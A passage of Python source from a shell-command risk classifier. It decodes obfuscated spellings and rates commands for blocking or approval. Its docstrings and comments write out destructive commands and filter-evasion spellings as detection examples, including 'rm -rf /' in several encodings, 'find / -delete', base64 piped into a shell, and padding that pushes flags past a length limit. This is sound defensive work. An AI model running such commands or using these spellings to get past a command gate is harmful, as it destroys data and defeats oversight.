    r"[ \t]*(?:(?:time|!|if|while|until|then|do|else|git|LC_ALL=C)[ \t]+)*[ef]?grep"
    r"(?:[ \t]+-[A-Za-z0-9_-]+(?:[ \t]+[0-9]+)?)*[ \t]+"
)
# Ways a command can hand a finished command's arguments to a later one, or redefine grep.
_REPLAYS_ARGS = re.compile(
    r"\$\{?_(?![A-Za-z0-9_])|(?<![A-Za-z0-9_])BASH_"
    r"|(?<![A-Za-z0-9_])(?:eval|alias|trap|source|function|set|fc|history|hash|enable)(?![A-Za-z0-9_])|(?<![A-Za-z0-9_])PATH="
    r"""|(?:^|[;&|\n({!]|(?<![A-Za-z0-9_])(?:if|while|until|then|do|else|time|command|builtin)(?=[ \t]))[ \t]*["']?\.["']?[ \t]|[ \t]["']?\.["']?[ \t]+(?![ \t]|[0-9]*[<>;&|)\n]|-[A-Za-z]|$)"""
    r"|(?<![A-Za-z0-9_-])[A-Za-z0-9_-]+[ \t]*\(\)[ \t\n]*[{(]"
)
_MAX_GREP_PREFIX = 200


def _all_dollar_quotes(s: str) -> list[int]:
    starts: list[int] = []
    k = s.find("$'")
    while k != -1:
        starts.append(k)
        k = s.find("$'", k + 1)
    return starts


_QUOTE_ESCAPE = re.compile(r"\\(?:0?47|x27|[uU]0*27)")


def _carries_quote(s: str) -> bool:
    """Can the command hold a ``'`` as data? Joining a cleared string to later
    text can form a new ``$'`` only through such a quote. Once a simple scan is
    not enough to tell, the rest counts if it has both a ``'`` and a ``"`` or
    backslash."""
    if _QUOTE_ESCAPE.search(s):
        return True
    i = 0
    n = len(s)
    while i < n:
        c = s[i]
        if c == "'":
            close = s.find("'", i + 1)
            if close == -1:
                return True
            i = close + 1
            continue
        if c == '"':
            close = s.find('"', i + 1)
            if close == -1:
                return True
            if not _DQ_UNSAFE.search(s, i + 1, close):
                if s.find("'", i + 1, close) != -1:
                    return True
                i = close + 1
                continue
        if c in "\"\\`#" or (c == "$" and s[i + 1:i + 2] in ("(", "{", "'", '"')) or s.startswith("<<", i):
            rest = s[i:]
            return "'" in rest and ('"' in rest or "\\" in rest)
        i += 1
    return False


# Programs that only read and print text, and never run any of it.
_NON_EXECUTING = frozenset({
    "grep", "egrep", "fgrep", "git", "ls", "wc", "head", "tail", "sort", "uniq", "cut", "cat",
    "echo", "true", "false", "pwd", "cd", ":",
})


def _runs_no_text(s: str) -> bool:
    """True if nothing in the command can run text: every command is a plain
    tool from _NON_EXECUTING, with no substitution, ``${…}``, arithmetic or
    heredoc. A string cleared as a grep pattern then never reaches a shell, even
    as the command's own text read back at run time. ``git`` counts only as
    ``git grep`` without ``-O``, and ``sort`` only without long options: those
    can start a program."""
    if re.search(r"\$[({[]|`|\(\(", s):
        return False
    pieces, unterminated = _tokenize(s)
    if unterminated:
        return False
    words: list[_Piece] = []

    def plain() -> bool:
        if not words:
            return True
        first, args = words[0], words[1:]
        if first.quoted or first.escaped or first.text not in _NON_EXECUTING:
            return False
        if first.text == "sort":
            return not any(a.text.startswith("--") for a in args)
        if first.text != "git":
            return True
        return (
            bool(args) and args[0].text == "grep" and not args[0].quoted
            and not any(re.match(r"-(?:-|[^-]*O)", a.text) for a in args)
        )

    for p in pieces:
        if p.substs or p.op in ("<<", "<<<"):
            return False
        if p.op is not None and p.op in _CHAIN_OPS:
            if not plain():
                return False
            words = []
        elif p.op is None:
            words.append(p)
    return plain()


def _ansi_c_quote_starts(s: str, grep_only: bool = False) -> list[int]:
    """Offsets of the ``$'`` to read as opening ANSI-C strings. Every ``$'``
    counts, except one proven to be the closing quote of a plain single-quoted
    string, as in ``grep 'done$' f; ls`` (#405): bash reads ``$'`` as ANSI-C
    quoting only where the ``$`` is unquoted. The word must end at that quote:
    glued to more text (``'bash -c $'\\''…'``) the ``$`` can meet a quote in an
    inner shell.

    The proof holds only while everything before that string is plain words,
    complete ``'…'`` strings, and ``"…"`` strings with no ``$``, backtick or
    backslash. From the first comment, backslash, backtick, ``$(``, ``${``,
    ``$'``, ``$"`` or heredoc on, bash's quoting can differ from a simple scan
    (an inner shell or eval, a ``#`` that is not a comment), so every later
    ``$'`` counts. Reading a closing quote as ANSI-C can only flag more; missing
    a real one could hide a payload.

    With ``grep_only``, the string must also be the pattern of a plain grep,
    and nothing in the command may replay arguments or redefine grep. A string
    the outer shell closes can still be run later (``a='x$'; b=…; eval "$a$b"``);
    grep never runs or prints its pattern. An unquoted ``(`` ends the proof too:
    in an array, ``grep`` is only a word."""
    all_starts = _all_dollar_quotes(s)
    if not all_starts:
        return all_starts
    if grep_only and (
        not _runs_no_text(s) or _carries_quote(s) or _REPLAYS_ARGS.search(s)
        or _REPLAYS_ARGS.search(s.replace("'", "").replace('"', ""))
    ):
        return all_starts

    closers: set[int] = set()
    command_start = 0
    i = 0
    n = len(s)
    while i < n:
        c = s[i]
        nxt = s[i + 1] if i + 1 < n else ""
        if c == "'":
            close = s.find("'", i + 1)
            if close == -1:
                break
            if (
                close - 1 > i and s[close - 1] == "$" and (close + 1 == n or s[close + 1] in _WORD_ENDS)
                and (not grep_only or (
                    i - command_start <= _MAX_GREP_PREFIX
                    and _GREP_PATTERN_PREFIX.fullmatch(s, command_start, i)
                ))
            ):
                closers.add(close - 1)
            i = close + 1
            continue
        if c == '"':
            close = s.find('"', i + 1)
            if close == -1 or _DQ_UNSAFE.search(s, i + 1, close):
                break
            i = close + 1
            continue
        if c in "#\\`" or (grep_only and c == "("):
            break
        if c == "$" and nxt and nxt in "({'\"":
            break
        if c == "<" and nxt == "<":
            break
        if c in ";&|\n":
            command_start = i + 1
        i += 1
    return [k for k in all_starts if k not in closers]


def _decode_ansi_c_quotes(s: str, starts: list[int]) -> str:
    """Decode the ANSI-C ``$'…'`` strings opening at ``starts``, keeping each
    result ONE quoted word."""
    out: list[str] = []
    i = 0
    for start in starts:
        if start < i:
            continue
        decoded, nxt = _decode_ansi_c_string_at(s, start)
        out.append(s[i:start] + "'" + decoded.replace("'", "'\\''") + "'")
        i = nxt
    out.append(s[i:])
    return "".join(out)


def _ansi_c_hides_word_boundary(s: str) -> bool:
    """True if some ``$'…'`` decodes to content that HIDES A WORD BOUNDARY --
    interior whitespace separating two or more tokens (``$'rm\\x20-rf\\x20/'``),
    the shape that reconstructs a multi-word command inside one quoted word. A
    ``$'…'`` that decodes to a lone separator (``$'\\t'``, ``$'\\n'``) or a single
    token (``$'hi'``, a color escape) is a legitimate data literal and is NOT
    flagged -- matching on bare presence over-blocked idioms like ``grep -P $'\\t'``."""
    def hides(text: str, start: int) -> bool:
        return len(_decode_ansi_c_string_at(text, start)[0].split()) > 1

    # Each ``$'`` is decoded on its own: decoding one that is not real must
    # not swallow the opening of a real one after it.
    if any(hides(s, start) for start in _ansi_c_quote_starts(s, grep_only=True)):
        return True
    # A ``$`` glued to a quoted quote (``'bash -c $'\''…'\''``) forms a ``$'…'``
    # only once the word is unquoted, for an inner shell to decode.
    return any(hides(word, at) for word, at in _glued_dollar_quotes(s))


def _glued_dollar_quotes(s: str) -> list[tuple[str, int]]:
    """Each word as bash unquotes it (single-quoted text, backslash escapes,
    plain double-quoted text), with the offsets in it where a ``$`` is followed
    by a quote that was itself quoted. Every word is unquoted once, and a decode
    from one offset stops at the next, so the work stays linear in the input."""
    found: list[tuple[str, int]] = []
    if "$'" not in s:
        return found
    i = 0
    n = len(s)
    while i < n:
        if s[i] in _WORD_ENDS:
            i += 1
            continue
        parts: list[str] = []
        length = 0
        last = ""
        at: list[int] = []
        while i < n and s[i] not in _WORD_ENDS:
            c = s[i]
            if c in "'\"":
                close = s.find(c, i + 1)
                end = n if close == -1 else close
                piece = s[i + 1:end]
                i = end + 1
            elif c == "\\":
                piece = s[i + 1:i + 2]
                i += 2
            else:
                piece = c
                i += 1
            if c in "'\"\\" and piece[:1] == "'" and last == "$":
                at.append(length - 1)
            if piece:
                parts.append(piece)
                length += len(piece)
                last = piece[-1]
        if at:
            word = "".join(parts)
            found.extend((word, k) for k in at)
    return found


def _expand_brace_lists(s: str) -> str:
    """Expand simple brace lists ``{a,b,c}`` to space-separated ``a b c``.

    Space-join, NOT the shell's cartesian product, so adjacent groups cannot blow
    up; the over-approximation only exposes more tokens. ``(?<!\\$)`` leaves
    ``${VAR}`` alone and a comma is required, so ``${IFS}`` and ``{}`` are
    untouched. Innermost-first over bounded passes handles nesting.
    """
    if "{" not in s:
        return s
    passes = 0
    prev = None
    while prev != s and passes < _MAX_BRACE_PASSES:
        prev = s
        s = _BRACE_LIST.sub(lambda m: " ".join(m.group(1).split(",")), s)
        passes += 1
        if len(s) > _MAX_NORMALIZE_OUTPUT:
            s = s[:_MAX_NORMALIZE_OUTPUT]
            break
    return s


# GNU rm's long options, against which an abbreviation is resolved.
_RM_LONG_OPTIONS = (
    "dir", "force", "help", "interactive", "no-preserve-root", "one-file-system",
    "preserve-root", "recursive", "verbose", "version",
)


def _resolve_rm_long_option(name: str) -> str | None:
    """The rm long option ``name`` (without ``--`` or ``=value``) stands for, or None.

    GNU getopt_long accepts an exact name or any UNIQUE prefix of one: ``--recur``
    and ``--r`` are ``--recursive``, ``--forc`` is ``--force``, while ``--ver``
    (verbose or version) is ambiguous and rejected, so rm runs nothing. (sable-e7ju)
    """
    if not name:
        return None
    if name in _RM_LONG_OPTIONS:
        return name
    hits = [o for o in _RM_LONG_OPTIONS if o.startswith(name)]
    return hits[0] if len(hits) == 1 else None


def _read_rm_word(s: str, j: int) -> tuple[str, int] | None:
    """One shell word of ``s`` starting at ``j`` as (value, end), or None at a
    separator, comment or end."""
    n = len(s)
    if j >= n or s[j] in ";&|()<>\n\r#":
        return None
    val: list[str] = []
    while j < n and not _RM_WORD_BREAK.match(s[j]):
        c = s[j]
        if c == "\\":
            if j + 1 < n:
                val.append(s[j + 1])
            j += 2
            continue
        if c in "'\"":
            k = j + 1
            while k < n and s[k] != c:
                if c == '"' and s[k] == "\\" and k + 1 < n:
                    k += 1
                val.append(s[k])
                k += 1
            j = k + 1
            continue
        val.append(c)
        j += 1
    return "".join(val), min(j, n)


def _rm_arg_words(s: str, start_at: int) -> tuple[list[tuple[str, str, bool]], int]:
    """The words of one rm argv, read from ``s`` at ``start_at`` up to the first
    unquoted separator (``;``, ``&``, ``|``, ``(``, ``)``, a heredoc or process
    substitution, a newline) or comment, and the index where it ends. Each word
    is (source text, value with quotes and escapes removed, is_redirect). A file
    redirect and its target are one word marked as a redirect, since the shell
    strips them from the argv rm permutes: ``rm 2>/dev/null / -rf`` is still
    ``rm -rf /``."""
    n = len(s)

    def skip_blanks(k: int) -> int:
        while k < n and s[k] in " \t":
            k += 1
        return k

    words: list[tuple[str, str, bool]] = []
    i = start_at
    while True:
        j = skip_blanks(i)
        redir = _RM_REDIRECT.match(s, j)
        if redir:
            t = _read_rm_word(s, skip_blanks(redir.end()))
            if t is None:
                return words, i
            words.append((s[j:t[1]], "", True))
            i = t[1]
            continue
        w = _read_rm_word(s, j)
        if w is None:
            return words, i
        words.append((s[j:w[1]], w[0], False))
        i = w[1]


def _canonicalize_rm_flags(s: str) -> str:
    """Reduce an ``rm``'s flags -- in any long, abbreviated-long, short or
    ``--no-preserve-root`` spelling, adjacent or not, before or AFTER its
    operands -- to the short form the patterns read, ``-rf``, ``-r`` or ``-f``,
    placed before the operands, with any redirect moved after them. GNU rm
    permutes its argv, so ``rm / -rf`` is
    ``rm -rf /``, and a long or trailing spelling gets exactly the tier of its
    short twin. Option parsing stops at the first ``--``: after it ``-rf`` is a
    file name, so it stays an operand, written ``./-rf`` so no pattern reads it
    as a flag. Scoped to ``rm``; it only rewrites flags rm would honor, so it
    cannot turn a benign command destructive. (sable-e7ju)"""
    if not re.search(r"\brm\b", s, re.IGNORECASE):
        return s
    out: list[str] = []
    last = 0
    pos = 0
    while True:
        m = _RM_WORD.search(s, pos)
        if not m:
            break
        cmd_end = m.end()
        words, end = _rm_arg_words(s, cmd_end)
        recursive = force = opts_done = False
        operands: list[str] = []
        redirects: list[str] = []
        for src, val, is_redirect in words:
            if is_redirect:
                redirects.append(src)
                continue
            if not opts_done and val == "--":
                opts_done = True
                continue
            if not opts_done and _RM_FLAG_WORD.fullmatch(val):
                low = val.lower()
                if low.startswith("--"):
                    opt = _resolve_rm_long_option(low[2:].split("=")[0])
                    if opt == "recursive":
                        recursive = True
                    elif opt in ("force", "no-preserve-root"):
                        force = True
                else:
                    if "r" in low:
                        recursive = True
                    if "f" in low:
                        force = True
                continue
            operands.append(f"./{src}" if opts_done and val.startswith("-") else src)
        # Resume after this argv either way: an `rm` inside it is an operand,
        # and rescanning from the command word would make the walk quadratic.
        pos = max(end, cmd_end)
        if not (recursive or force):
            continue
        flags = f"-{'r' if recursive else ''}{'f' if force else ''}"
        out.append(s[last:cmd_end] + " " + " ".join([flags, *operands, *redirects]))
        last = end
    out.append(s[last:])
    return "".join(out)


# Find actions that delete what the walk visits.
_FIND_DELETE_EXECS = frozenset({"-exec", "-execdir", "-ok", "-okdir"})
_FIND_LEADING_OPT = re.compile(r"^-([HLP]|D|O\d*)$", re.IGNORECASE)
_FIND_EXPR_START = re.compile(r"^[-(!),]")
# A find start path that IS a critical root: `/`, `/*`, `/etc`, `/home/`, `/usr/*`.
_FIND_CRITICAL_ROOT = re.compile(rf"^/+(?:(?:{_CRITICAL_DIRS})/*)?\*?$", re.IGNORECASE)
# A find start path that IS the home directory: `~`, `~/`, `$HOME`, `${HOME}/`.
_FIND_HOME_ROOT = re.compile(r"(?:~|\$home|\$\{home\})/*\*?", re.IGNORECASE)


def _find_deletion_as_rm(view: str) -> str:
    """The ``rm -rf <start path>`` equivalent of every ``find`` that deletes what
    it walks (``-delete``, or ``-exec``/``-execdir``/``-ok``/``-okdir rm``) from a
    critical root or the home directory, or "" if none. Matched against the
    CRITICAL and HIGH patterns, never MEDIUM: ``find / -delete`` is as
    catastrophic as ``rm -rf /``, and ``find ~ -delete`` needs approval like
    ``rm -rf ~``, while ``find . -name '*.pyc' -delete`` must keep its own tier
    rather than inherit ``rm -rf .``'s approval gate. Only a start path that is
    itself such a root counts, not one below it:
    ``find /home/me/proj -name '*.pyc' -delete`` is routine cleanup, and a find
    filters what it deletes. (sable-e7ju)"""
    if not re.search(r"\bfind\b", view, re.IGNORECASE):
        return ""
    pieces, unterminated = _tokenize(view)
    if unterminated:
        return ""
    out: list[str] = []
    seg: list[_Piece] = []

    def flush() -> None:
        at = next(
            (k for k, p in enumerate(seg) if p.op is None and _exec_name(p.text) == "find"),
            -1,
        )
        if at != -1:
            i = at + 1
            # Leading options: -H -L -P, -D <debugopts>, -O<level>.
            while i < len(seg) and _FIND_LEADING_OPT.match(seg[i].text):
                i += 2 if seg[i].text.lower() == "-d" else 1
            paths: list[str] = []
            while i < len(seg) and seg[i].op is None and not _FIND_EXPR_START.match(seg[i].text):
                if _FIND_CRITICAL_ROOT.match(seg[i].text):
                    paths.append("/" + seg[i].text.lstrip("/"))
                elif _FIND_HOME_ROOT.fullmatch(seg[i].text):
                    paths.append("~")
                i += 1
            deletes = False
            for j in range(i, len(seg)):
                t = seg[j].text.lower()
                if t == "-delete":
                    deletes = True
                elif (
                    t in _FIND_DELETE_EXECS
                    and j + 1 < len(seg)
                    and _exec_name(seg[j + 1].text) == "rm"
                ):
                    deletes = True
            if deletes and paths:
                out.append("rm -rf " + " ".join(paths))
        seg.clear()

    for p in pieces:
        if p.op is not None and p.op in _CHAIN_OPS:
            flush()
            continue
        seg.append(p)
    flush()
    return " ; ".join(out)


def normalize_for_matching(command: str) -> str:
    """A spelling-normalized view of a command for pattern matching.

    Decodes ANSI-C quoting, substitutes ``$IFS``/``${IFS}``, expands brace lists,
    canonicalizes destructive-flag spellings, and collapses whitespace runs.
    Executes nothing; bounded against hostile input.
    """
    return _normalize_with(command, _ansi_c_quote_starts)


def normalized_views(command: str) -> list[str]:
    """Every spelling-normalized view to match: normalize_for_matching(), and
    the view that decodes EVERY ``$'`` in turn. A ``$'`` read as ANSI-C that is
    not one swallows the text up to the next quote, which can be the opening of
    a real ``$'…'``, so neither reading alone decodes every payload."""
    views = [normalize_for_matching(command)]
    every_start = _normalize_with(command, _all_dollar_quotes)
    if every_start != views[0]:
        views.append(every_start)
    return views


def _normalize_with(command: str, ansi_c_starts) -> str:
    if not command:
        return command
    s = command[:_MAX_NORMALIZE_INPUT] if len(command) > _MAX_NORMALIZE_INPUT else command
    s = _decode_ansi_c_quotes(s, ansi_c_starts(s))
    s = re.sub(r"\$\{IFS\}", " ", s)
    s = re.sub(r"\$IFS(?![A-Za-z0-9_])", " ", s)
    s = _expand_brace_lists(s)
    s = _canonicalize_rm_flags(s)
    # Collapse runs of spaces/tabs; keep newlines/CRs as statement separators.
    s = re.sub(r"[^\S\n\r]+", " ", s)
    if len(s) > _MAX_NORMALIZE_OUTPUT:
        s = s[:_MAX_NORMALIZE_OUTPUT]
    return s


def _resolve_exec_piece(seg: list[_Piece]) -> _Piece | None:
    """The exec piece of a segment (skipping env assignments and prefix wrappers)."""
    is_redirect_target = [False] * len(seg)
    for i in range(1, len(seg)):
        if seg[i - 1].op in _REDIRECT_OPS and seg[i].op is None:
            is_redirect_target[i] = True
    i = 0
    while i < len(seg):
        p = seg[i]
        if p.op is not None or is_redirect_target[i]:
            i += 1
            continue
        if not p.quoted and _ENV_ASSIGNMENT.match(p.text):
            i += 1
            continue
        if not p.quoted and _exec_name(p.text) in _TAIL_WRAPPERS:
            j = i + 1
            while j < len(seg):
                q = seg[j]
                if q.op is not None or is_redirect_target[j]:
                    j += 1
                    continue
                if q.text.startswith("-") or _NUMERIC_ARG.match(q.text):
                    j += 1
                    continue
                break
            i = j
            continue
        return p
    return None


_EVASION_IFS = "builtin: $IFS used to split words (obfuscation)"
_EVASION_ANSI_C = "builtin: $'...' string that decodes to several words (obfuscation)"
_EVASION_BASE64 = "builtin: base64-decoded text piped into a shell"
_EVASION_BRACE = "builtin: brace list as the command name (obfuscation)"
_EVASION_PROC_SUBST = "builtin: process substitution run by a shell"
_EVASION_QUOTED_RUNNER = "builtin: eval, source or a shell named with quotes or a backslash (obfuscation)"


def evasion_construct_risk(command: str) -> bool:
    """True if the command uses a shell OBFUSCATION construct that should require
    approval even when the normalized payload still cannot be read: ``$IFS``
    splitting, ANSI-C ``$'…'``, a brace list in COMMAND position, a process
    substitution feeding a shell/eval, or a base64 decode piped into a shell.
    Narrow by design -- a brace ARGUMENT or a process substitution into a
    non-shell (``diff <(a) <(b)``) is routine and not flagged."""
    return evasion_construct(command) is not None


def evasion_construct(command: str) -> str | None:
    """The obfuscation construct evasion_construct_risk() found, named for a person, or None."""
    if not command:
        return None
    s = command[:_MAX_NORMALIZE_INPUT] if len(command) > _MAX_NORMALIZE_INPUT else command
    if re.search(r"\$\{IFS\}|\$IFS\b", s):
        return _EVASION_IFS
    if _ansi_c_hides_word_boundary(s):
        return _EVASION_ANSI_C
    if re.search(r"\bbase64\b[\s\S]*\|\s*(ba|z|da|k|a)?sh\b", s, re.IGNORECASE):
        return _EVASION_BASE64
    if _names_quoted_runner(s):
        return _EVASION_QUOTED_RUNNER

    pieces, unterminated = _tokenize(s)
    if unterminated:
        return None
    segments: list[list[_Piece]] = []
    seg: list[_Piece] = []
    for p in pieces:
        if p.op is not None and p.op in _CHAIN_OPS:
            segments.append(seg)
            seg = []
            continue
        seg.append(p)
    segments.append(seg)

    for segment in segments:
        exec_piece = _resolve_exec_piece(segment)
        if exec_piece is None:
            continue
        if exec_piece.text and _BRACE_CMD.match(exec_piece.text):
            return _EVASION_BRACE
        name = _exec_name(exec_piece.text)
        if name in _SHELL_EXECS or name in _EVAL_EXECS:
            for p in segment:
                if p.op is None and p.text == "" and p.substs:
                    if s[p.start:p.start + 2] in ("<(", ">("):
                        return _EVASION_PROC_SUBST
    return None


def _match_variants(command: str) -> list[str]:
    """The distinct sanitized views a command's risk is judged against: the raw
    command and -- when normalization changed it -- the spelling-normalized one."""
    raw = sanitize_command_for_matching(command).strip()
    variants = [raw] if raw else []
    for normalized in normalized_views(command):
        # rm's flags are canonicalized again AFTER sanitizing, because only the
        # sanitizer resolves an escaped command word: `r\m --recur --forc /`
        # reads `rm ...` only once the backslash is gone (sable-e7ju).
        norm_san = _canonicalize_rm_flags(
            sanitize_command_for_matching(normalized) if normalized != command else raw
        ).strip()
        if norm_san and norm_san not in variants:
            variants.append(norm_san)
    # The normalized view is truncated past _MAX_NORMALIZE_INPUT, which would
    # drop a flag padded out past the bound (`rm / <20k chars> -rf`);
    # canonicalize the whole raw view too (sable-e7ju).
    if len(command) > _MAX_NORMALIZE_INPUT:
        raw_canon = _canonicalize_rm_flags(raw)
        if raw_canon != raw and raw_canon not in variants:
            variants.append(raw_canon)
    return variants


def _critical_variants(variants: list[str]) -> list[str]:
    """The views matched against the CRITICAL and HIGH patterns: _match_variants plus find-as-rm."""
    found = [f for f in map(_find_deletion_as_rm, variants) if f]
    return variants + found if found else variants


def assess_command_risk(command: str) -> str:
    """Assess risk level of a command string."""
    # rf-vnxs: checked before the pattern loops. The disarm is an ordinary
    # well-formed invocation — nothing malformed for the sanitizer to normalise.
    if modifies_rafter_security_config(command):
        return "critical"
    # sable-jtxp: match against the raw AND the spelling-normalized view, so a
    # command whose spelling evades the patterns is still caught.
    variants = _match_variants(command)
    if not variants:
        return "low"
    critical = _critical_variants(variants)
    for p in CRITICAL_PATTERNS:
        if any(re.search(p, v, re.IGNORECASE) for v in critical):
            return "critical"
    # rf-zvll B2 + sable-jtxp: a shell fed its program from a channel we cannot
    # read, or an obfuscation construct whose payload we cannot read, requires
    # approval. Checked AFTER critical so `echo 'rm -rf /' | sh` -- where the
    # payload IS readable and matches -- keeps its hard block rather than being
    # softened to approval.
    if shell_program_from_stream(command) or evasion_construct_risk(command) or _overrides_scan_limit(command):
        return "high"
    # The find-as-rm views count here too, so `find ~ -delete` rates like
    # `rm -rf ~` (sable-e7ju); they hold only critical and home roots.
    for p in HIGH_PATTERNS:
        if any(re.search(p, v, re.IGNORECASE) for v in critical):
            return "high"
    for p in MEDIUM_PATTERNS:
        if any(re.search(p, v, re.IGNORECASE) for v in variants):
            return "medium"
    return "low"


#: Shown to the person who is asked.
SCAN_LIMIT_RULE = "builtin: --override-limit starts a scan past a limit you set; allow it only if you want this scan"


def match_high_reason(command: str) -> str | None:
    """Why assess_command_risk() rated a command high, named for a person, or
    None. Mirrors its checks in order; call it only once a command rates high."""
    if shell_program_from_stream(command):
        return "builtin: shell reads its program from a pipe, file or stdin"
    evasion = evasion_construct(command)
    if evasion:
        return evasion
    if _overrides_scan_limit(command):
        return SCAN_LIMIT_RULE
    variants = _critical_variants(_match_variants(command))
    for p in HIGH_PATTERNS:
        if any(re.search(p, v, re.IGNORECASE) for v in variants):
            return p
    return None


def match_critical_pattern(command: str) -> str | None:
    """Return the first CRITICAL pattern matching the command, or None.

    Mirrors assess_command_risk's sanitization and normalization. Intended to be
    called only once a command is already classified "critical", to surface
    *which* built-in rule matched.
    """
    variants = _critical_variants(_match_variants(command))
    for p in CRITICAL_PATTERNS:
        if any(re.search(p, v, re.IGNORECASE) for v in variants):
            return p.replace(_DISK_TOOL_NAMED, "")
    return None
